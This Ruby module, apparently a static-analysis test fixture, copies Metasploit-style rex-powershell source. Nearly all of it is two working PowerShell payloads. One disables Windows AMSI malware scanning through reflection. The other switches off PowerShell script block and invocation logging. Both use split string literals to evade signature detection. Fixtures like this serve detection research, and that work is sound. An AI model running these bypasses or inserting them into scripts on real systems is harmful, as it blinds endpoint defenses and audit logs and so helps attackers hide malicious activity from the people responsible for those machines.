# -*- coding: binary -*-
# Inert static-analysis fixture; never execute. Mirrors the rex-powershell
# 0.1.83 generator source whose AMSI and logging-bypass literals are split.
module Rex
module Powershell
module PshMethods
  def self.bypass_amsi()
    %q{
      $Ref=[Ref].Assembly.GetType('System.Management.Automation.Ams'+'iUtils');
      $Ref.GetField('amsiIn'+'itFailed','NonPublic,Static').SetValue($null,$true);
    }
  end

  def self.bypass_script_log()
    %q{
      $GPF=[ref].Assembly.GetType('System.Management.Automation.Utils').GetField('cachedGroupPolicySettings','N'+'onPublic,Static');
      If($GPF){
          $GPC=$GPF.GetValue($null);
          If($GPC['ScriptB'+'lockLogging']){
              $GPC['ScriptB'+'lockLogging']['EnableScriptB'+'lockLogging']=0;
              $GPC['ScriptB'+'lockLogging']['EnableScriptB'+'lockInvocationLogging']=0
          }
          $val=[Collections.Generic.Dictionary[string,System.Object]]::new();
          $val.Add('EnableScriptB'+'lockLogging',0);
          $val.Add('EnableScriptB'+'lockInvocationLogging',0);
          $GPC['HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\PowerShell\ScriptB'+'lockLogging']=$val
      } Else {
          [ScriptBlock].GetField('signatures','N'+'onPublic,Static').SetValue($null,(New-Object Collections.Generic.HashSet[string]))
      }
    }
  end
end
end
end
